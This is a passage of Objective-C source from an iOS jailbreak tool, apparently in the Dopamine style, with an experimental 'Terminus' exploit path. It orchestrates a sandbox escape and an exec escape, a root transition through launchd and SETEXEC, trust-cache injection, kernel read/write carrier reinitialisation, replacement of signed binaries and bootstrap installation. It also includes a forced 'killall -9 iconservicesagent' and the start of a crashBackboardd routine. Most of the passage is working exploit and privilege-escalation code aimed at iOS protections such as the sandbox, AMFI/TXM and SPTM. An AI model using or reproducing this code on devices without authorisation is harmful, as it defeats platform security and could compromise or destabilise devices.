        terminusExecAllowed = DOTerminusDumpSandboxChecks();
        terminusAppExecAllowed = gDOTerminusAppExecAllowed;
        terminusForkAllowed = gDOTerminusSandboxForkAllowed;
        DOTerminusDumpSPTMFrames();
        if (geteuid() != 0 || getenv("TERMINUS_ROOT_EXEC")) {
            // The extension that DOTerminusSandboxEscape() injects stays on this
            // process's sandbox label and is what the MAC label-update hook sees
            // during the root transition. The clean-label experiment skips it so
            // the exec transition starts from the pristine app profile; it only
            // exists to prove whether the injected extension is what makes the
            // post-exec signature policy kill the image.
            BOOL skipPreExecEsc = (geteuid() != 0) &&
                [[[NSBundle mainBundle] objectForInfoDictionaryKey:@"TerminusSkipSandboxEscape"] boolValue];
            if (skipPreExecEsc) {
                DOTerminusLog(@"stage: pre-exec sandbox escape skipped (clean label experiment)");
            } else {
            DOTerminusProbeTrustCache();
            int sbxResult = DOTerminusSandboxEscape();
            DOTerminusLog(@"stage: sbx escape result=%d", sbxResult);
            if (sbxResult == 0) {
                terminusSBXEscaped = YES;
                DOTerminusLogSBXReadTest();
                NSString *docsForProbes = DOTerminusDocsPath();
                DOTerminusCheckExecMarker(docsForProbes);
                DOTerminusCopyCrashReports();
                DOTerminusPublishTmpBreadcrumbs(@"post-sbx");
            }
            terminusExecEscaped = DOTerminusExecEscape([NSBundle mainBundle].executablePath.fileSystemRepresentation);
            DOTerminusLog(@"stage: exec escape result=%d", terminusExecEscaped);
            DOTerminusDumpKernelSandboxState();
            terminusExecAllowed = DOTerminusDumpSandboxChecks();
            terminusAppExecAllowed = gDOTerminusAppExecAllowed;
            terminusForkAllowed = gDOTerminusSandboxForkAllowed;
            DOTerminusLog([NSString stringWithFormat:
                @"stage: post-sbx sbx=%d exec_escape=%d fork=%d exec=%d app_exec=%d",
                terminusSBXEscaped, terminusExecEscaped, terminusForkAllowed,
                terminusExecAllowed, terminusAppExecAllowed]);
            }
        }
        }
    }

    if ([self usingTerminusExploit] && geteuid() != 0) {
        if (gJBTerminusLaunchdRoot) {
            NSString *appPath = [NSBundle mainBundle].executablePath;
            NSString *docsPath = DOTerminusDocsPath();
            // No trustcache upload here: on this kernel the trust-cache list
            // sits in monitor-protected memory, and inserting into it before
            // the spawn took the device down in the previous run
            // (Unexpected fault in kernel physical aperture). The root child
            // asks the kernel service only after it is running.
            // The root child waits for a go marker before starting its flow;
            // the parent stays alive here (kernel service thread) and writes it
            // before the spawn so no ready handshake is needed.
            NSString *readyPath = [docsPath stringByAppendingPathComponent:@"terminus.root.ready"];
            NSString *goPath = [docsPath stringByAppendingPathComponent:@"terminus.root.go"];
            NSString *pidPath = [docsPath stringByAppendingPathComponent:@"terminus.root.pid"];
            NSFileManager *fm = [NSFileManager defaultManager];
            [fm removeItemAtPath:readyPath error:nil];
            [fm removeItemAtPath:pidPath error:nil];
            [[@"go\n" dataUsingEncoding:NSUTF8StringEncoding] writeToFile:goPath atomically:YES];
            DOTerminusLog(@"stage: launchd root transition (%@)", appPath.lastPathComponent);
            int launchdResult = gJBTerminusLaunchdRoot(
                appPath.fileSystemRepresentation,
                docsPath.fileSystemRepresentation);
            if (launchdResult == 0) {
                *errOut = [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedGetRoot
                    userInfo:@{NSLocalizedDescriptionKey:
                        @"Terminus root child started through launchd; the parent keeps the kernel service alive (see terminus.root.log)"}];
            }
            else {
                *errOut = [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedGetRoot
                    userInfo:@{NSLocalizedDescriptionKey:
                        [NSString stringWithFormat:@"Terminus launchd root transition failed (%d); see terminus.log", launchdResult]}];
            }
            return;
        }

        DOTerminusLog([NSString stringWithFormat:
            @"stage: sandbox probe sbx=%d exec_escape=%d fork=%d exec=%d app_exec=%d",
            terminusSBXEscaped, terminusExecEscaped, terminusForkAllowed,
            terminusExecAllowed, terminusAppExecAllowed]);
        BOOL canSetExec = (gJBTerminusSetExecSpawn != NULL);
        if (!terminusAppExecAllowed && !canSetExec) {
            *errOut = [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedGetRoot
                userInfo:@{NSLocalizedDescriptionKey:
                    [NSString stringWithFormat:@"Terminus sandbox probe: sbx=%d exec_escape=%d fork=%d exec=%d app_exec=%d; log written",
                        terminusSBXEscaped, terminusExecEscaped, terminusForkAllowed,
                        terminusExecAllowed, terminusAppExecAllowed]}];
            return;
        }

        DOTerminusLog(@"stage: SPTM-safe root exec (sandbox permits process transition)");
        NSString *appPath = [NSBundle mainBundle].executablePath;
        if (terminusForkAllowed) {
            int rootExecResult = -1;
            if (gJBTerminusRootExec) {
                rootExecResult = gJBTerminusRootExec(appPath.fileSystemRepresentation);
            }
            if (rootExecResult != 0) {
                NSString *message;
                if (rootExecResult == 1) {
                    message = @"Terminus milestone reached (root/bootstrap/trustcache; see log)";
                }
                else if (rootExecResult == 2) {
                    message = @"Terminus jailbreak flow completed; userspace reboot in progress";
                }
                else if (rootExecResult == -2) {
                    message = @"Terminus root obtained; child flow did not complete (see log)";
                }
                else {
                    message = [NSString stringWithFormat:@"Terminus root exec failed (%d)", rootExecResult];
                }
                *errOut = [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedGetRoot userInfo:@{NSLocalizedDescriptionKey: message}];
                return;
            }
        }
        else if (gJBTerminusSetExecSpawn) {
            NSString *docsPath = DOTerminusDocsPath();
            NSString *docsEnv = [NSString stringWithFormat:@"TERMINUS_ROOT_DOCS=%@", docsPath];
            // SETEXEC replaces this process, so there is no parent left to
            // release the root child. Pre-create the go marker it waits for.
            NSString *goPath = [docsPath stringByAppendingPathComponent:@"terminus.root.go"];
            [[@"go\n" dataUsingEncoding:NSUTF8StringEncoding] writeToFile:goPath atomically:YES];

            // Diagnostic mode (Info.plist TerminusSetExecJbtool): SETEXEC the
            // ESign-signed JBTool helper straight from the app bundle. This
            // isolates the AMFI/TXM acceptance question from the app-image
            // exec: if jbtool runs, our signed code is executable as root and
            // helpers can carry the jailbreak even when re-execing the app
            // binary fails.
            BOOL jbtoolProbe = [[[NSBundle mainBundle] objectForInfoDictionaryKey:@"TerminusSetExecJbtool"] boolValue];
            if (jbtoolProbe) {
                NSString *bundlePath = [NSBundle mainBundle].bundlePath;
                NSString *tool = [bundlePath stringByAppendingPathComponent:@"Frameworks/JBTool.framework/JBTool"];
                if (![[NSFileManager defaultManager] fileExistsAtPath:tool]) {
                    tool = [bundlePath stringByAppendingPathComponent:@"Frameworks/jbtool"];
                }
                NSString *outPath = [docsPath stringByAppendingPathComponent:@"jbtool.out"];
                NSString *errPath = [docsPath stringByAppendingPathComponent:@"jbtool.stderr.out"];
                [[NSFileManager defaultManager] removeItemAtPath:outPath error:nil];
                [[NSFileManager defaultManager] removeItemAtPath:errPath error:nil];
                if (!tool.length || ![[NSFileManager defaultManager] fileExistsAtPath:tool]) {
                    DOTerminusLog(@"stage: setexec JBTOOL probe skipped (helper missing)");
                } else {
                    char *toolArgv[] = {
                        (char *)tool.fileSystemRepresentation,
                        (char *)outPath.fileSystemRepresentation,
                        NULL
                    };
                    char *toolEnvp[] = {
                        (char *)"HOME=/var/root",
                        (char *)docsEnv.UTF8String,
                        (char *)"PATH=/usr/bin:/bin",
                        NULL
                    };
                    if (gJBTerminusSetExecRedirect) {
                        gJBTerminusSetExecRedirect(errPath.fileSystemRepresentation);
                    }
                    DOTerminusLog(@"stage: SPTM-safe root setexec JBTOOL probe -> %@", tool.lastPathComponent);
                    int toolResult = gJBTerminusSetExecSpawn(tool.fileSystemRepresentation, toolArgv, toolEnvp);
                    *errOut = [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedGetRoot
                        userInfo:@{NSLocalizedDescriptionKey:
                            [NSString stringWithFormat:@"Terminus setexec JBTOOL probe failed (%d)", toolResult]}];
                    return;
                }
            }

            // Diagnostic mode (Info.plist TerminusSetExecTrunc): SETEXEC
            // /usr/bin/truncate with a size argument and a marker path in
            // Documents. The marker is a filesystem side effect, so it proves
            // the new image reached userland regardless of which fd table the
            // spawn's file actions touched, and the marker's owner records the
            // uid the exec'd process ran with (0 if the sugid transition
            // worked). The next launch stats the marker after the sandbox
            // escape (DOTerminusCheckExecMarker).
            BOOL truncProbe = [[[NSBundle mainBundle] objectForInfoDictionaryKey:@"TerminusSetExecTrunc"] boolValue];
            if (truncProbe) {
                NSString *markerPath = [docsPath stringByAppendingPathComponent:@"terminus.exec.trunc"];
                NSString *outPath = [docsPath stringByAppendingPathComponent:@"terminus.trunc.out"];
                NSString *rootMarkerPath = @"/private/var/db/terminus.exec.rootmarker";
                [[NSFileManager defaultManager] removeItemAtPath:markerPath error:nil];
                [[NSFileManager defaultManager] removeItemAtPath:outPath error:nil];
                [[NSFileManager defaultManager] removeItemAtPath:rootMarkerPath error:nil];
                char *truncArgv[] = {
                    (char *)"/usr/bin/truncate",
                    (char *)"-s",
                    (char *)"424242",
                    (char *)markerPath.fileSystemRepresentation,
                    (char *)rootMarkerPath.fileSystemRepresentation,
                    NULL
                };
                char *truncEnvp[] = {
                    (char *)docsEnv.UTF8String,
                    (char *)"PATH=/usr/bin:/bin:/usr/sbin:/sbin",
                    NULL
                };
                if (gJBTerminusSetExecRedirect) {
                    gJBTerminusSetExecRedirect(outPath.fileSystemRepresentation);
                }
                DOTerminusLog(@"stage: SPTM-safe root setexec TRUNC probe -> /usr/bin/truncate marker=%@ out=%@",
                    markerPath.lastPathComponent, outPath.lastPathComponent);
                int truncResult = gJBTerminusSetExecSpawn("/usr/bin/truncate", truncArgv, truncEnvp);
                *errOut = [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedGetRoot
                    userInfo:@{NSLocalizedDescriptionKey:
                        [NSString stringWithFormat:@"Terminus setexec TRUNC probe failed (%d)", truncResult]}];
                return;
            }
            // Root channel: an already-open, non-CLOEXEC Documents file passed
            // through the exec. The dyld constructor and main() write their raw
            // markers to this descriptor, so the new image can prove it reached
            // userland even if the post-exec sandbox label denies opening files.
            NSString *chanPath = [docsPath stringByAppendingPathComponent:@"terminus.root.chan"];
            int chanFd = open(chanPath.fileSystemRepresentation,
                O_WRONLY | O_CREAT | O_TRUNC | O_APPEND, 0644);
            NSString *chanEnv = [NSString stringWithFormat:@"TERMINUS_ROOT_CHAN_FD=%d", chanFd];
            DOTerminusLog([NSString stringWithFormat:
                @"stage: root channel fd=%d path=%@", chanFd, chanPath.lastPathComponent]);

            char *setexecArgv[] = { (char *)appPath.fileSystemRepresentation, NULL };
            char *setexecEnvp[] = {
                (char *)"TERMINUS_ROOT_EXEC=1",
                (char *)docsEnv.UTF8String,
                (char *)chanEnv.UTF8String,
                (char *)"HOME=/var/root",
                (char *)"TMPDIR=/var/tmp",
                (char *)"PATH=/usr/bin:/bin:/usr/sbin:/sbin:/var/jb/usr/bin:/var/jb/bin",
                (char *)"TERMINUS_DEBUG_SERVER=1",
                NULL
            };
            DOTerminusLog(@"stage: SPTM-safe root setexec transition");
            NSString *lastPidPath = [docsPath stringByAppendingPathComponent:@"terminus.lastpid"];
            [[NSString stringWithFormat:@"%d\n", getpid()] writeToFile:lastPidPath
                atomically:YES encoding:NSUTF8StringEncoding error:nil];
            int setexecResult = gJBTerminusSetExecSpawn(appPath.fileSystemRepresentation, setexecArgv, setexecEnvp);
            if (chanFd >= 0) close(chanFd);
            if (setexecResult == 0) {
                // Diagnostic spawn mode: the root child loaded and is running
                // as uid 0 in its own process; this parent stays alive idle.
                DOTerminusLog(@"stage: root child spawned in its own process; parent idling");
                *errOut = [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedGetRoot
                    userInfo:@{NSLocalizedDescriptionKey:
                        @"Terminus root child spawned; parent idle (see terminus.root.log/chan)"}];
                return;
            }
            *errOut = [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedGetRoot
                userInfo:@{NSLocalizedDescriptionKey:
                    [NSString stringWithFormat:@"Terminus setexec root transition failed (%d)", setexecResult]}];
            return;
        }
        else {
            *errOut = [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedGetRoot
                userInfo:@{NSLocalizedDescriptionKey:@"Terminus has exec permission but no root transition hook"}];
            return;
        }
    }

    gSystemInfo.jailbreakSettings.markAppsAsDebugged = appJITEnabled;
    gSystemInfo.jailbreakSettings.jetsamMultiplier = jetsamMultiplierOption ? (jetsamMultiplierOption.doubleValue / 2) : 0;
    
    [[DOUIManager sharedInstance] sendLog:DOLocalizedString(@"Building Phys R/W Primitive") debug:NO];
    *errOut = [self buildPhysRWPrimitive];
    if (*errOut) {
        [self cleanUpExploits];
        return;
    }
    [[DOUIManager sharedInstance] sendLog:DOLocalizedString(@"Cleaning Up Exploits") debug:NO];
    *errOut = [self cleanUpExploits];
    if (*errOut) return;
    
    // We will not be able to reset this after elevating privileges, so do it now
    if (removeJailbreakEnabled) [[DOPreferenceManager sharedManager] setPreferenceValue:@NO forKey:@"removeJailbreakEnabled"];

    [[DOUIManager sharedInstance] sendLog:DOLocalizedString(@"Elevating Privileges") debug:NO];
    *errOut = [self elevatePrivileges];

    if (*errOut) return;
    *errOut = [self showNonDefaultSystemApps];
    if (*errOut) {
        [self cleanUpPostExploitation];
        return;
    }
    *errOut = [self ensureDevModeEnabled];
    if (*errOut) {
        [self cleanUpPostExploitation];
        return;
    }

    // Now that we are unsandboxed, populate the jailbreak root path
    *errOut = [[DOEnvironmentManager sharedManager] ensureJailbreakRootExists];
    if (*errOut) {
        if ([self terminusRootChild] && gSystemInfo.jailbreakInfo.rootPath &&
            gSystemInfo.jailbreakInfo.rootPath[0]) {
            DOTerminusLog([NSString stringWithFormat:
                @"stage: ensureJailbreakRootExists incomplete on Terminus (%@); continuing with rootPath=%s",
                (*errOut).localizedDescription, gSystemInfo.jailbreakInfo.rootPath]);
            *errOut = nil;
        } else if ([self terminusRootChild]) {
            // /private/preboot could not be written (read-only mount or a
            // denied remount from the retained app sandbox). Fall back to a
            // rootless layout on the data volume: the bootstrap extractor
            // skips the preboot check when the root is not under /private/preboot,
            // updateVarJbSymlink then points /var/jb at it.
            NSString *fallbackRoot = @"/private/var/jb-root";
            NSFileManager *fm = [NSFileManager defaultManager];
            NSError *rootErr = nil;
            if (![fm fileExistsAtPath:fallbackRoot]) {
                [fm createDirectoryAtPath:fallbackRoot withIntermediateDirectories:YES attributes:nil error:&rootErr];
            }
            if ([fm fileExistsAtPath:fallbackRoot]) {
                gSystemInfo.jailbreakInfo.rootPath = strdup(fallbackRoot.UTF8String);
                DOTerminusLog([NSString stringWithFormat:
                    @"stage: ensureJailbreakRootExists failed on Terminus (%@); rootPath fallback %s",
                    (*errOut).localizedDescription, fallbackRoot.UTF8String]);
                *errOut = nil;
            } else {
                DOTerminusLog([NSString stringWithFormat:
                    @"stage: rootPath fallback failed on Terminus (create %s: %@)",
                    fallbackRoot.UTF8String, rootErr.localizedDescription ?: @"?"]);
                [self cleanUpPostExploitation];
                return;
            }
        } else {
            [self cleanUpPostExploitation];
            return;
        }
    }

    *errOut = [[DOEnvironmentManager sharedManager] prepareBootstrap];
    if (*errOut) {
        if ([self terminusRootChild]) {
            DOTerminusLog([NSString stringWithFormat:
                @"stage: prepareBootstrap incomplete on Terminus (%@); continuing",
                (*errOut).localizedDescription]);
            *errOut = nil;
        } else {
            return;
        }
    }
    if ([self usingTerminusExploit] && getenv("TERMINUS_ROOT_EXEC")) {
        // Root child with a fresh carrier and an extracted bootstrap: swap the
        // ad-hoc bootstrap/basebin files for the ESign-signed copies shipped in
        // the app bundle and trust the basebin trust cache. The AMFI/jbtool
        // probes below are diagnostic only (Info.plist TerminusRootProbe): the
        // jailbreak flow must continue into the environment setup afterwards,
        // and the jbtool SETEXEC probe replaces this process when it runs.
        BOOL rootProbe = [[[NSBundle mainBundle] objectForInfoDictionaryKey:@"TerminusRootProbe"] boolValue];
        DOTerminusLog([NSString stringWithFormat:@"root probe: begin (diagnostics=%d)", rootProbe]);
        DOTerminusApplySignedBinaries();
        if (rootProbe) {
            DOTerminusRunAmfiProbe();
        }
        NSError *probeTcError = [self loadBasebinTrustcache];
        DOTerminusLog([NSString stringWithFormat:@"root probe: loadBasebinTrustcache -> %@",
            probeTcError ? probeTcError.localizedDescription : @"ok"]);
        DOTerminusLog(@"root probe: end");

        // The root child still carries the app sandbox, so the posix_spawn
        // attempts above are refused at fork before AMFI is reached. Test AMFI
        // for real by re-using the in-place SETEXEC transition (launchd cred
        // for the exec checks) to replace this process with the dev-signed
        // helper. If TXM accepts it, jbtool runs and writes jbtool.out; this
        // process is replaced either way, so the marker records the attempt.
        if (rootProbe && gJBTerminusSetExecSpawn) {
            const char *docsEnv = getenv("TERMINUS_ROOT_DOCS");
            NSString *docs = (docsEnv && docsEnv[0])
                ? [NSString stringWithUTF8String:docsEnv]
                : [[[[NSFileManager defaultManager] URLsForDirectory:NSDocumentDirectory inDomains:NSUserDomainMask] firstObject] path];
            NSString *markerPath = [docs stringByAppendingPathComponent:@"terminus.root.milestone"];
            NSString *setexecTool = JBROOT_PATH(@"/jbtool");
            if ([[NSFileManager defaultManager] fileExistsAtPath:setexecTool]) {
                NSString *outPath = [docs stringByAppendingPathComponent:@"jbtool.out"];
                [[NSFileManager defaultManager] removeItemAtPath:outPath error:nil];
                [[@"setexec-jbtool\n" dataUsingEncoding:NSUTF8StringEncoding] writeToFile:markerPath atomically:YES];
                DOTerminusLog(@"root probe: setexec into /var/jb/jbtool");
                char *argv[] = { (char *)setexecTool.fileSystemRepresentation, (char *)outPath.fileSystemRepresentation, NULL };
                char *envp[] = { (char *)"HOME=/var/root", (char *)"PATH=/usr/bin:/bin", NULL };
                int r = gJBTerminusSetExecSpawn(setexecTool.fileSystemRepresentation, argv, envp);
                DOTerminusLog([NSString stringWithFormat:@"root probe: setexec returned %d errno=%d", r, errno]);
                [[@"setexec-failed\n" dataUsingEncoding:NSUTF8StringEncoding] writeToFile:markerPath atomically:YES];
                // The exec patcher tore the KRW carrier down inside the exec
                // window. Since the exec did not happen, rebuild the carrier so
                // the root child keeps kernel access behind the debug console.
                int (*reinitFn)(void) = (int (*)(void))dlsym(RTLD_DEFAULT, "terminus_krw_reinit");
                int (*activeFn)(void) = (int (*)(void))dlsym(RTLD_DEFAULT, "terminus_krw_active");
                int reinitStatus = reinitFn ? reinitFn() : -999;
                DOTerminusLog([NSString stringWithFormat:@"root probe: krw reinit=%d active=%d", reinitStatus, activeFn ? activeFn() : -1]);
                // Reaching this line means the in-place exec did not happen
                // (normally AMFI/TXM refused the dev-signed helper, so
                // posix_spawn returned EPERM). Stop here instead of running
                // the rest of the bootstrap flow with a dead kernel primitive.
                *errOut = [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedGetRoot
                    userInfo:@{NSLocalizedDescriptionKey:
                        [NSString stringWithFormat:@"root probe: SETEXEC into jbtool returned %d (exec refused; see terminus.log)", r]}];
                return;
            }
        }
    }
    setenv("PATH", "/sbin:/bin:/usr/sbin:/usr/bin:/var/jb/sbin:/var/jb/bin:/var/jb/usr/sbin:/var/jb/usr/bin", 1);
    setenv("TERM", "xterm-256color", 1);

    *errOut = [[DOEnvironmentManager sharedManager] updateBootLogo];
    if (*errOut) {
        [self cleanUpPostExploitation];
        return;
    }
    
    if (!tweaksEnabled) {
        printf("Creating safe mode marker file since tweaks were disabled in settings\n");
        [[NSData data] writeToFile:JBROOT_PATH(@"/basebin/.safe_mode") atomically:YES];
    }
    
    [[DOUIManager sharedInstance] sendLog:DOLocalizedString(@"Loading BaseBin TrustCache") debug:NO];
    *errOut = [self loadBasebinTrustcache];
    if (*errOut) {
        if ([self terminusRootChild]) {
            // On SPTM/TXM devices the trustcache list and its nodes are
            // monitor-protected; the upload is guarded (no writes happen when
            // the safety probe fails) and only reports an error. Keep going so
            // the flow still reaches the finalisation below.
            DOTerminusLog([NSString stringWithFormat:
                @"stage: loadBasebinTrustcache failed on Terminus (%@); continuing",
                (*errOut).localizedDescription]);
            *errOut = nil;
        } else {
            [self cleanUpPostExploitation];
            return;
        }
    }

    if ([self usingTerminusExploit] && getenv("TERMINUS_ROOT_EXEC")) {
        int jbctlResult = exec_cmd(JBROOT_PATH("/basebin/jbctl"), NULL);
        DOTerminusLog([NSString stringWithFormat:@"stage: basebin jbctl exec status %d", jbctlResult]);
        const char *docsEnv = getenv("TERMINUS_ROOT_DOCS");
        NSString *documentsDirectory = (docsEnv && docsEnv[0])
            ? [NSString stringWithUTF8String:docsEnv]
            : [[[[NSFileManager defaultManager] URLsForDirectory:NSDocumentDirectory inDomains:NSUserDomainMask] firstObject] path];
        NSString *markerPath = [documentsDirectory stringByAppendingPathComponent:@"terminus.root.milestone"];
        [[@"trustcache\n" dataUsingEncoding:NSUTF8StringEncoding] writeToFile:markerPath atomically:YES];
        // Continue into injectLaunchdHook; on Terminus its boomerang wait has a
        // timeout instead of blocking forever.
    }

    if (removeJailbreakEnabled) {
        *errOut = [self removeJailbreak];
        [self cleanUpPostExploitation];
        if (!*errOut) *didRemove = YES;
        return;
    }

    [[DOUIManager sharedInstance] sendLog:DOLocalizedString(@"Initializing Environment") debug:NO];
    *errOut = [self injectLaunchdHook];
    if (*errOut) {
        if ([self usingTerminusExploit] && getenv("TERMINUS_ROOT_EXEC")) {
            // The launchd hook needs a userspace-carrier handoff Terminus does
            // not have; keep going into protection/bootstrap finalisation so
            // the on-disk jailbreak (packages, Sileo) is installed regardless.
            DOTerminusLog([NSString stringWithFormat:@"stage: launchd hook failed (%@); continuing", (*errOut).localizedDescription]);
            *errOut = nil;
        }
        else {
            [self cleanUpPostExploitation];
            return;
        }
    }
    
    // After the launchd hook is initialized, we need to make the app believe the device is jailbroken
    [[DOEnvironmentManager sharedManager] setJailbroken:YES withVersion:[NSString stringWithContentsOfFile:JBROOT_PATH(@"/basebin/.version") encoding:NSUTF8StringEncoding error:nil]];
    
    // Now that we can, protect important system files by bind mounting on top of them
    // This will be always be done during the userspace reboot
    // We also do it now though in case there is a failure between the now step and the userspace reboot
    [[DOUIManager sharedInstance] sendLog:DOLocalizedString(@"Initializing Protection") debug:NO];
    *errOut = [self applyProtection];
    if (*errOut) {
        if ([self terminusRootChild]) {
            // Protection goes through jbctl -> launchd jbserver, which Terminus
            // does not have (and fork is refused by the sandbox retained from
            // the app). Keep the flow moving so the on-disk pieces land.
            DOTerminusLog([NSString stringWithFormat:
                @"stage: applyProtection unavailable on Terminus (%@); continuing",
                (*errOut).localizedDescription]);
            *errOut = nil;
        } else {
            [self cleanUpPostExploitation];
            return;
        }
    }

    [[DOUIManager sharedInstance] sendLog:DOLocalizedString(@"Applying Bind Mount") debug:NO];
    *errOut = [self createFakeLib];
    if (*errOut) {
        if ([self terminusRootChild]) {
            DOTerminusLog([NSString stringWithFormat:
                @"stage: createFakeLib unavailable on Terminus (%@); continuing",
                (*errOut).localizedDescription]);
            *errOut = nil;
        } else {
            [self cleanUpPostExploitation];
            return;
        }
    }

    // Unsandbox iconservicesagent so that app icons can work
    DOTerminusLog(@"stage: killall iconservicesagent (best effort)");
    int killallResult = exec_cmd_trusted(JBROOT_PATH("/usr/bin/killall"), "-9", "iconservicesagent", NULL);
    DOTerminusLog([NSString stringWithFormat:@"stage: killall iconservicesagent -> %d", killallResult]);

    *errOut = [self finalizeBootstrapIfNeeded];
    if (*errOut) {
        if ([self terminusRootChild]) {
            DOTerminusLog([NSString stringWithFormat:
                @"stage: finalizeBootstrap incomplete on Terminus (%@); continuing",
                (*errOut).localizedDescription]);
            *errOut = nil;
        } else {
            [self cleanUpPostExploitation];
            return;
        }
    }

    if ([self usingTerminusExploit] && getenv("TERMINUS_ROOT_EXEC")) {
        // finalizeBootstrap runs `dpkg -i sileo.deb` (installPackageManagers),
        // which unpacks the stock, ad-hoc Sileo.app binary and giveMeRoot over
        // the patched ESign-signed copies applied before it. Put the patched
        // copies back so the installed Sileo is the one that can call
        // giveMeRoot on /var/jb/Applications/Sileo.app/Sileo.
        DOTerminusApplySignedBinaries();
        BOOL sileoPresent = [[NSFileManager defaultManager] fileExistsAtPath:
            JBROOT_PATH(@"/Applications/Sileo.app/Sileo")];
        DOTerminusLog([NSString stringWithFormat:
            @"stage: sileo present=%d path=%s", sileoPresent,
            JBROOT_PATH(@"/Applications/Sileo.app/Sileo")]);
        [[DOEnvironmentManager sharedManager] setJailbroken:YES withVersion:[NSString stringWithContentsOfFile:JBROOT_PATH(@"/basebin/.version") encoding:NSUTF8StringEncoding error:nil]];
    }

    [[DOEnvironmentManager sharedManager] setIDownloadEnabled:idownloadEnabled needsUnsandbox:NO];
    
    [[DOUIManager sharedInstance] sendLog:DOLocalizedString(@"Checking For Duplicate Apps") debug:NO];
    *errOut = [self ensureNoDuplicateApps];
    if (*errOut) {
        if ([self terminusRootChild]) {
            // Cosmetic LaunchServices consistency check; the jailbreak files
            // and Sileo are already in place, so let finalize run.
            DOTerminusLog([NSString stringWithFormat:
                @"stage: ensureNoDuplicateApps failed on Terminus (%@); continuing",
                (*errOut).localizedDescription]);
            *errOut = nil;
        }
        else {
            [self cleanUpPostExploitation];
            *showLogs = NO;
            return;
        }
    }
    *errOut = [self cleanUpPostExploitation];


    //printf("Starting launch daemons...\n");
    //exec_cmd_trusted(JBROOT_PATH("/usr/bin/uicache"), "-a", NULL);
    //exec_cmd_trusted(JBROOT_PATH("/usr/bin/launchctl"), "bootstrap", "system", JBROOT_PATH("/Library/LaunchDaemons"), NULL);
    //exec_cmd_trusted(JBROOT_PATH("/usr/bin/launchctl"), "bootstrap", "system", JBROOT_PATH("/basebin/LaunchDaemons"), NULL);
    // Note: This causes the app to freeze in some instances due to launchd only having physrw_pte, we might want to only do it when neccessary
    // It's only neccessary when we don't immediately userspace reboot
    
    printf("Done!\n");
}

- (void)finalize
{
    if ([self terminusRootChild] && getenv("TERMINUS_LAUNCHD_ROOT")) {
        DOTerminusLog(@"finalize: launchd mode (single boot, no userspace reboot)");
        NSString *uicachePath = [NSString stringWithUTF8String:JBROOT_PATH("/usr/bin/uicache")];
        if (uicachePath.length &&
            [[NSFileManager defaultManager] fileExistsAtPath:uicachePath]) {
            int r = exec_cmd_trusted(uicachePath.fileSystemRepresentation, "-a", NULL);
            DOTerminusLog(@"finalize: uicache -a status %d", r);
        } else {
            DOTerminusLog(@"finalize: uicache missing; Sileo registration skipped");
        }
        DOTerminusKernelShutdownParent();
        DOTerminusLog(@"finalize: parent carrier released");
        return;
    }
    [[DOUIManager sharedInstance] sendLog:DOLocalizedString(@"Rebooting Userspace") debug:NO];
    if ([self usingTerminusExploit]) {
        // Terminus root child: fork is refused by the sandbox it kept from the
        // app, so the only way to run uicache (LaunchServices registration of
        // /var/jb/Applications/Sileo.app) is the in-place SETEXEC transition.
        // It needs the carrier alive, so it runs before the shutdown below; a
        // successful SETEXEC replaces this process and never returns.
        if ([self terminusRootChild] && gJBTerminusSetExecSpawn) {
            const char *uicache = JBROOT_PATH("/usr/bin/uicache");
            if (uicache && [[NSFileManager defaultManager]
                    fileExistsAtPath:[NSString stringWithUTF8String:uicache]]) {
                DOTerminusLog([NSString stringWithFormat:
                    @"finalize: SETEXEC uicache -a (%s)", uicache]);
                char *uicacheArgv[] = { (char *)uicache, (char *)"-a", NULL };
                char *uicacheEnvp[] = {
                    (char *)"HOME=/var/root",
                    (char *)"PATH=/var/jb/usr/bin:/var/jb/bin:/usr/bin:/bin",
                    NULL
                };
                int uicacheResult = gJBTerminusSetExecSpawn(uicache,
                    uicacheArgv, uicacheEnvp);
                DOTerminusLog([NSString stringWithFormat:
                    @"finalize: SETEXEC uicache returned %d", uicacheResult]);
                int (*reinitFn)(void) = (int (*)(void))dlsym(RTLD_DEFAULT, "terminus_krw_reinit");
                int reinitStatus = reinitFn ? reinitFn() : -999;
                DOTerminusLog([NSString stringWithFormat:
                    @"finalize: krw reinit after failed uicache exec=%d", reinitStatus]);
            } else {
                DOTerminusLog(@"finalize: uicache not present; skipping SETEXEC");
            }
        }
        // Restore the carrier's kernel queue before the app dies.
        // NOTE: handing primitives to launchd after a userspace reboot is not
        // implemented yet on Terminus; this keeps the reboot panic-free.
        void (*shutdownFn)(void) = (void (*)(void))dlsym(RTLD_DEFAULT, "terminus_krw_shutdown");
        if (shutdownFn) shutdownFn();
    }
    [[DOEnvironmentManager sharedManager] rebootUserspace];
}

- (IOSurfaceRef)allocatePurpleGfxMemWithSize:(size_t)size
{
    NSDictionary *surfaceProperties = @{
        @"IOSurfaceMemoryRegion" : @"PurpleGfxMem",
        @"IOSurfaceAllocSize" : @(size),
    };
    return IOSurfaceCreate((__bridge CFDictionaryRef)surfaceProperties);
}

- (BOOL)surfaceIsContiguous:(IOSurfaceRef)surface
{
    vm_address_t mem_addr = (vm_address_t)IOSurfaceGetBaseAddress(surface);
    vm_size_t mem_size = (vm_size_t)IOSurfaceGetAllocSize(surface);
    vm_region_submap_short_info_data_64_t info = {0};
    uint32_t count = VM_REGION_SUBMAP_SHORT_INFO_COUNT_64;
    natural_t depth = 9999999;
    
    kern_return_t kr = vm_region_recurse_64(mach_task_self(), &mem_addr, &mem_size, &depth, (vm_region_recurse_info_t)&info, &count);
    return (kr == 0 && info.share_mode == SM_EMPTY && info.object_id != 0);
}

- (BOOL)contiguousMappingWorks
{
    IOSurfaceRef surface = [self allocatePurpleGfxMemWithSize:0x8000];
    if (surface == NULL) return false;
    
    BOOL contiguous = [self surfaceIsContiguous:surface];
    CFRelease(surface);
    return contiguous;
}

- (BOOL)contiguousMappingWorkaroundNeeded
{
    DOExploit *kernelExploit = [DOExploitManager sharedManager].selectedKernelExploit;
    if ([kernelExploit hasRequirement:@"contiguousMapping"]) {
        return ![self contiguousMappingWorks];
    }
    return NO;
}

- (int)crashBackboardd
{
#pragma pack(push, 4)
    typedef struct {
        mach_msg_header_t header;
